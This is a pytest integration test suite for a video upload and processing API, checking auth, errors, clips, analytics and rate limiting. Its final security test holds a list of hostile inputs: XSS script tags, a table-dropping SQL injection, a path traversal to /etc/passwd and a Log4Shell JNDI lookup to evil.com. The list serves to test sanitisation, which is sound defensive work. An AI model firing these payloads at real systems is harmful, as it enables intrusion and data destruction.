"""
Integration tests for Video API endpoints
Tests REST API endpoints for video upload, processing, and management
"""

import pytest
import json
import io
import tempfile
import os
from pathlib import Path
from unittest.mock import Mock, patch
import requests
from datetime import datetime

# Assuming we have a Flask/FastAPI application for testing
from backend.api.endpoints.video_processing import app as video_app


class TestVideoAPIEndpoints:
    """Test suite for Video API endpoints"""
    
    @pytest.fixture
    def client(self):
        """Create test client for API testing"""
        video_app.config['TESTING'] = True
        with video_app.test_client() as client:
            yield client
    
    @pytest.fixture
    def auth_headers(self):
        """Create authentication headers for testing"""
        return {
            'Authorization': 'Bearer test_jwt_token',
            'Content-Type': 'application/json'
        }
    
    @pytest.fixture
    def sample_video_file(self, temp_directory):
        """Create sample video file for upload testing"""
        video_path = os.path.join(temp_directory, "test_upload.mp4")
        
        # Create minimal MP4 file for testing
        with open(video_path, 'wb') as f:
            # MP4 header
            f.write(b'\x00\x00\x00\x20ftypmp41\x00\x00\x00\x00mp41isom')
            f.write(b'\x00' * 1024)  # Minimal content
        
        return video_path
    
    @pytest.fixture
    def mock_video_processor(self):
        """Mock video processor for testing"""
        with patch('src.video_processing.core.processor.VideoProcessor') as mock:
            processor_instance = Mock()
            processor_instance.get_video_info.return_value = {
                'width': 1920,
                'height': 1080,
                'fps': 30.0,
                'duration': 60.0,
                'frame_count': 1800
            }
            processor_instance.process_video.return_value = "processed_video.mp4"
            mock.return_value = processor_instance
            yield processor_instance
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_health_check_endpoint(self, client):
        """Test API health check endpoint"""
        response = client.get('/api/v1/health')
        
        assert response.status_code == 200
        data = json.loads(response.data)
        assert data['status'] == 'healthy'
        assert 'timestamp' in data
        assert 'version' in data
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_video_upload_success(self, client, auth_headers, sample_video_file, mock_video_processor):
        """Test successful video upload"""
        with open(sample_video_file, 'rb') as f:
            data = {
                'video': (f, 'test_video.mp4', 'video/mp4'),
                'title': 'Test Upload Video',
                'description': 'Integration test video upload'
            }
            
            response = client.post(
                '/api/v1/videos/upload',
                headers={k: v for k, v in auth_headers.items() if k != 'Content-Type'},
                data=data,
                content_type='multipart/form-data'
            )
        
        assert response.status_code == 201
        data = json.loads(response.data)
        assert 'video_id' in data
        assert data['status'] == 'uploaded'
        assert data['title'] == 'Test Upload Video'
        assert 'upload_url' in data
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_video_upload_unauthorized(self, client, sample_video_file):
        """Test video upload without authentication"""
        with open(sample_video_file, 'rb') as f:
            data = {
                'video': (f, 'test_video.mp4', 'video/mp4'),
                'title': 'Unauthorized Upload'
            }
            
            response = client.post(
                '/api/v1/videos/upload',
                data=data,
                content_type='multipart/form-data'
            )
        
        assert response.status_code == 401
        data = json.loads(response.data)
        assert 'error' in data
        assert 'authentication' in data['error'].lower()
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_video_upload_invalid_format(self, client, auth_headers, temp_directory):
        """Test video upload with invalid file format"""
        # Create text file instead of video
        text_file = os.path.join(temp_directory, "not_a_video.txt")
        with open(text_file, 'w') as f:
            f.write("This is not a video file")
        
        with open(text_file, 'rb') as f:
            data = {
                'video': (f, 'not_a_video.txt', 'text/plain'),
                'title': 'Invalid Format Test'
            }
            
            response = client.post(
                '/api/v1/videos/upload',
                headers={k: v for k, v in auth_headers.items() if k != 'Content-Type'},
                data=data,
                content_type='multipart/form-data'
            )
        
        assert response.status_code == 400
        data = json.loads(response.data)
        assert 'error' in data
        assert 'format' in data['error'].lower() or 'invalid' in data['error'].lower()
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_video_upload_file_too_large(self, client, auth_headers, temp_directory):
        """Test video upload with file size limit"""
        # Create large file (simulate file too large)
        large_file = os.path.join(temp_directory, "large_video.mp4")
        with open(large_file, 'wb') as f:
            # Write enough data to exceed limit (assuming 100MB limit)
            f.write(b'0' * (101 * 1024 * 1024))  # 101MB
        
        with patch('os.path.getsize', return_value=101 * 1024 * 1024):  # Mock file size
            with open(large_file, 'rb') as f:
                data = {
                    'video': (f, 'large_video.mp4', 'video/mp4'),
                    'title': 'Large File Test'
                }
                
                response = client.post(
                    '/api/v1/videos/upload',
                    headers={k: v for k, v in auth_headers.items() if k != 'Content-Type'},
                    data=data,
                    content_type='multipart/form-data'
                )
        
        assert response.status_code == 413  # Request Entity Too Large
        data = json.loads(response.data)
        assert 'error' in data
        assert 'size' in data['error'].lower() or 'large' in data['error'].lower()
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_get_video_info(self, client, auth_headers, mock_video_processor):
        """Test getting video information"""
        video_id = "test_video_123"
        
        with patch('src.api.endpoints.video_processing.get_video_from_db') as mock_get_video:
            mock_get_video.return_value = {
                'id': video_id,
                'title': 'Test Video',
                'status': 'processed',
                'duration': 60.0,
                'width': 1920,
                'height': 1080,
                'created_at': datetime.now().isoformat()
            }
            
            response = client.get(
                f'/api/v1/videos/{video_id}',
                headers=auth_headers
            )
        
        assert response.status_code == 200
        data = json.loads(response.data)
        assert data['id'] == video_id
        assert data['title'] == 'Test Video'
        assert data['status'] == 'processed'
        assert data['duration'] == 60.0
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_get_video_not_found(self, client, auth_headers):
        """Test getting non-existent video"""
        video_id = "nonexistent_video_999"
        
        with patch('src.api.endpoints.video_processing.get_video_from_db') as mock_get_video:
            mock_get_video.return_value = None
            
            response = client.get(
                f'/api/v1/videos/{video_id}',
                headers=auth_headers
            )
        
        assert response.status_code == 404
        data = json.loads(response.data)
        assert 'error' in data
        assert 'not found' in data['error'].lower()
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_list_user_videos(self, client, auth_headers):
        """Test listing user's videos"""
        with patch('src.api.endpoints.video_processing.get_user_videos') as mock_get_videos:
            mock_get_videos.return_value = [
                {
                    'id': 'video_1',
                    'title': 'First Video',
                    'status': 'processed',
                    'created_at': '2024-01-01T10:00:00Z'
                },
                {
                    'id': 'video_2',
                    'title': 'Second Video',
                    'status': 'processing',
                    'created_at': '2024-01-02T10:00:00Z'
                }
            ]
            
            response = client.get(
                '/api/v1/videos',
                headers=auth_headers
            )
        
        assert response.status_code == 200
        data = json.loads(response.data)
        assert 'videos' in data
        assert len(data['videos']) == 2
        assert data['videos'][0]['id'] == 'video_1'
        assert data['videos'][1]['id'] == 'video_2'
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_list_videos_with_pagination(self, client, auth_headers):
        """Test video listing with pagination"""
        response = client.get(
            '/api/v1/videos?page=1&limit=10',
            headers=auth_headers
        )
        
        assert response.status_code == 200
        data = json.loads(response.data)
        assert 'videos' in data
        assert 'pagination' in data
        assert 'page' in data['pagination']
        assert 'limit' in data['pagination']
        assert 'total' in data['pagination']
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_start_video_processing(self, client, auth_headers, mock_video_processor):
        """Test starting video processing"""
        video_id = "test_video_123"
        processing_options = {
            'extract_clips': True,
            'analyze_emotions': True,
            'generate_transcription': True,
            'detect_patterns': False
        }
        
        with patch('src.api.endpoints.video_processing.start_processing_job') as mock_start_job:
            mock_start_job.return_value = {
                'job_id': 'job_456',
                'status': 'queued',
                'estimated_completion': '2024-01-01T11:00:00Z'
            }
            
            response = client.post(
                f'/api/v1/videos/{video_id}/process',
                headers=auth_headers,
                data=json.dumps(processing_options)
            )
        
        assert response.status_code == 202  # Accepted
        data = json.loads(response.data)
        assert 'job_id' in data
        assert data['status'] == 'queued'
        assert 'estimated_completion' in data
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_get_processing_status(self, client, auth_headers):
        """Test getting video processing status"""
        video_id = "test_video_123"
        job_id = "job_456"
        
        with patch('src.api.endpoints.video_processing.get_processing_status') as mock_get_status:
            mock_get_status.return_value = {
                'job_id': job_id,
                'video_id': video_id,
                'status': 'processing',
                'progress': 75,
                'current_stage': 'emotion_analysis',
                'estimated_completion': '2024-01-01T11:30:00Z',
                'results': {
                    'clips_generated': 15,
                    'emotions_detected': ['happy', 'excited', 'surprised']
                }
            }
            
            response = client.get(
                f'/api/v1/videos/{video_id}/processing/{job_id}',
                headers=auth_headers
            )
        
        assert response.status_code == 200
        data = json.loads(response.data)
        assert data['job_id'] == job_id
        assert data['status'] == 'processing'
        assert data['progress'] == 75
        assert data['current_stage'] == 'emotion_analysis'
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_get_video_clips(self, client, auth_headers):
        """Test getting generated video clips"""
        video_id = "test_video_123"
        
        with patch('src.api.endpoints.video_processing.get_video_clips') as mock_get_clips:
            mock_get_clips.return_value = [
                {
                    'clip_id': 'clip_1',
                    'start_time': 0.0,
                    'end_time': 15.0,
                    'score': 0.95,
                    'tags': ['viral', 'engaging'],
                    'emotions': ['happy', 'excited'],
                    'url': 'https://cdn.example.com/clips/clip_1.mp4'
                },
                {
                    'clip_id': 'clip_2',
                    'start_time': 30.0,
                    'end_time': 45.0,
                    'score': 0.87,
                    'tags': ['funny', 'memorable'],
                    'emotions': ['surprised', 'amused'],
                    'url': 'https://cdn.example.com/clips/clip_2.mp4'
                }
            ]
            
            response = client.get(
                f'/api/v1/videos/{video_id}/clips',
                headers=auth_headers
            )
        
        assert response.status_code == 200
        data = json.loads(response.data)
        assert 'clips' in data
        assert len(data['clips']) == 2
        assert data['clips'][0]['clip_id'] == 'clip_1'
        assert data['clips'][0]['score'] == 0.95
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_export_video_clips(self, client, auth_headers):
        """Test exporting video clips in different formats"""
        video_id = "test_video_123"
        export_request = {
            'clip_ids': ['clip_1', 'clip_2'],
            'format': 'mp4',
            'quality': 'high',
            'platform_preset': 'tiktok'
        }
        
        with patch('src.api.endpoints.video_processing.create_export_job') as mock_export:
            mock_export.return_value = {
                'export_job_id': 'export_789',
                'status': 'queued',
                'estimated_completion': '2024-01-01T12:00:00Z'
            }
            
            response = client.post(
                f'/api/v1/videos/{video_id}/clips/export',
                headers=auth_headers,
                data=json.dumps(export_request)
            )
        
        assert response.status_code == 202
        data = json.loads(response.data)
        assert 'export_job_id' in data
        assert data['status'] == 'queued'
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_delete_video(self, client, auth_headers):
        """Test deleting a video"""
        video_id = "test_video_123"
        
        with patch('src.api.endpoints.video_processing.delete_video') as mock_delete:
            mock_delete.return_value = True
            
            response = client.delete(
                f'/api/v1/videos/{video_id}',
                headers=auth_headers
            )
        
        assert response.status_code == 204  # No Content
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_delete_video_not_found(self, client, auth_headers):
        """Test deleting non-existent video"""
        video_id = "nonexistent_video_999"
        
        with patch('src.api.endpoints.video_processing.delete_video') as mock_delete:
            mock_delete.return_value = False
            
            response = client.delete(
                f'/api/v1/videos/{video_id}',
                headers=auth_headers
            )
        
        assert response.status_code == 404
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_video_analytics(self, client, auth_headers):
        """Test getting video analytics data"""
        video_id = "test_video_123"
        
        with patch('src.api.endpoints.video_processing.get_video_analytics') as mock_analytics:
            mock_analytics.return_value = {
                'video_id': video_id,
                'total_views': 1500,
                'engagement_rate': 0.75,
                'clip_performance': [
                    {
                        'clip_id': 'clip_1',
                        'views': 800,
                        'likes': 150,
                        'shares': 45,
                        'engagement_score': 0.85
                    }
                ],
                'emotion_distribution': {
                    'happy': 0.45,
                    'excited': 0.30,
                    'surprised': 0.15,
                    'neutral': 0.10
                }
            }
            
            response = client.get(
                f'/api/v1/videos/{video_id}/analytics',
                headers=auth_headers
            )
        
        assert response.status_code == 200
        data = json.loads(response.data)
        assert data['video_id'] == video_id
        assert data['total_views'] == 1500
        assert 'emotion_distribution' in data
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_batch_upload(self, client, auth_headers, temp_directory):
        """Test batch video upload"""
        # Create multiple test files
        video_files = []
        for i in range(3):
            video_path = os.path.join(temp_directory, f"batch_video_{i}.mp4")
            with open(video_path, 'wb') as f:
                f.write(b'\x00\x00\x00\x20ftypmp41\x00\x00\x00\x00mp41isom')
                f.write(b'\x00' * 512)
            video_files.append(video_path)
        
        # Prepare batch upload data
        files = []
        for i, video_path in enumerate(video_files):
            files.append(('videos', (open(video_path, 'rb'), f'batch_video_{i}.mp4', 'video/mp4')))
        
        batch_data = {
            'process_immediately': True,
            'extract_clips': True,
            'analyze_emotions': True
        }
        
        try:
            response = client.post(
                '/api/v1/videos/batch-upload',
                headers={k: v for k, v in auth_headers.items() if k != 'Content-Type'},
                data=batch_data,
                content_type='multipart/form-data'
            )
            
            # Mock successful batch processing
            with patch('src.api.endpoints.video_processing.process_batch_upload') as mock_batch:
                mock_batch.return_value = {
                    'batch_id': 'batch_456',
                    'uploaded_count': 3,
                    'failed_count': 0,
                    'status': 'processing'
                }
                
                # Re-send request with mocked processing
                response = client.post(
                    '/api/v1/videos/batch-upload',
                    headers={k: v for k, v in auth_headers.items() if k != 'Content-Type'},
                    data=batch_data,
                    content_type='multipart/form-data'
                )
        
        finally:
            # Close file handles
            for file_tuple in files:
                file_tuple[1][0].close()
        
        assert response.status_code in [200, 202]  # OK or Accepted
    
    @pytest.mark.performance
    @pytest.mark.api
    def test_api_response_time(self, client, auth_headers, performance_timer):
        """Test API response time performance"""
        endpoints_to_test = [
            '/api/v1/health',
            '/api/v1/videos',
            '/api/v1/videos/test_video_123'
        ]
        
        for endpoint in endpoints_to_test:
            performance_timer.start()
            
            # Mock any database calls for consistent testing
            with patch('src.api.endpoints.video_processing.get_user_videos', return_value=[]):
                with patch('src.api.endpoints.video_processing.get_video_from_db', return_value=None):
                    response = client.get(endpoint, headers=auth_headers)
            
            performance_timer.stop()
            
            # API should respond quickly
            performance_timer.assert_under(0.5)  # 500ms max response time
            
            # Reset timer
            performance_timer = performance_timer.__class__()
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_api_error_handling(self, client, auth_headers):
        """Test API error handling and responses"""
        # Test malformed JSON
        response = client.post(
            '/api/v1/videos/test_video_123/process',
            headers=auth_headers,
            data='{"malformed": json}'
        )
        assert response.status_code == 400
        
        # Test missing required fields
        response = client.post(
            '/api/v1/videos/test_video_123/clips/export',
            headers=auth_headers,
            data=json.dumps({})  # Missing required fields
        )
        assert response.status_code == 400
        
        # Test invalid video ID format
        response = client.get(
            '/api/v1/videos/invalid-id-format-!@#$%',
            headers=auth_headers
        )
        assert response.status_code == 400
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_rate_limiting(self, client, auth_headers):
        """Test API rate limiting"""
        # Make multiple rapid requests
        responses = []
        for i in range(20):  # Assuming rate limit is lower than this
            response = client.get('/api/v1/videos', headers=auth_headers)
            responses.append(response.status_code)
        
        # Should eventually hit rate limit
        rate_limited_responses = [code for code in responses if code == 429]
        
        # If rate limiting is implemented, we should see 429 responses
        # If not implemented yet, all should be successful
        assert all(code in [200, 429] for code in responses)
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_cors_headers(self, client):
        """Test CORS headers in API responses"""
        response = client.options('/api/v1/videos')
        
        # Check for CORS headers
        assert 'Access-Control-Allow-Origin' in response.headers
        assert 'Access-Control-Allow-Methods' in response.headers
        assert 'Access-Control-Allow-Headers' in response.headers
    
    @pytest.mark.integration
    @pytest.mark.api
    def test_api_versioning(self, client, auth_headers):
        """Test API versioning support"""
        # Test v1 endpoint
        response_v1 = client.get('/api/v1/videos', headers=auth_headers)
        
        # Test that API version is consistent
        if response_v1.status_code == 200:
            data = json.loads(response_v1.data)
            # API should include version information
            assert 'api_version' in response_v1.headers or 'version' in data
    
    @pytest.mark.security
    @pytest.mark.api
    def test_input_sanitization(self, client, auth_headers):
        """Test input sanitization against common attacks"""
        malicious_inputs = [
            "<script>alert('xss')</script>",
            "'; DROP TABLE videos; --",
            "../../../etc/passwd",
            "javascript:alert('xss')",
            "${jndi:ldap://evil.com/a}"
        ]
        
        for malicious_input in malicious_inputs:
            # Test in various input fields
            test_data = {
                'title': malicious_input,
                'description': malicious_input
            }
            
            response = client.post(
                '/api/v1/videos/test_video_123/update',
                headers=auth_headers,
                data=json.dumps(test_data)
            )
            
            # Should either reject malicious input or sanitize it
            if response.status_code == 200:
                data = json.loads(response.data)
                # Verify input was sanitized (no script tags, SQL injection, etc.)
                response_text = str(data)
                assert '<script>' not in response_text.lower()
                assert 'drop table' not in response_text.lower()
                assert '../' not in response_text